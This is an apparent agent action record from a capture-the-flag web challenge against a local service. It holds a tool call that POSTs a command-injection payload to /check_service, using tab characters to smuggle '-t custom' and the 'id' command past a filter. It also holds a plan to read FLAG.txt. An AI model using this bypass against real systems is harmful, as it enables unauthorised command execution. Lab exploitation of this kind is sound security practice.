# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 制表符绕过校验，测试 -t custom 触发命令执行

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 观察是否回显 id 命令输出确认 RCE","directly_call_identifier":"bypass_tab_custom_7","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32856","body":"{\"service_name\": \"-t\\tcustom\\tid\"}","concurrent":1,"content-type":"application/json","method":"POST","paths":"/check_service","timeout":10},"human_readable_thought":"制表符绕过校验，测试 -t custom 触发命令执行","identifier":"bypass_tab_custom_cmd","next_movements":[{"id":"bypass_and_or_tab","op":"done"},{"content":"利用制表符绕过 service_name 校验，通过 check_service.sh -t custom 执行命令读取 FLAG.txt","id":"exploit_tab_bypass","op":"add"}],"server_name":""}
```

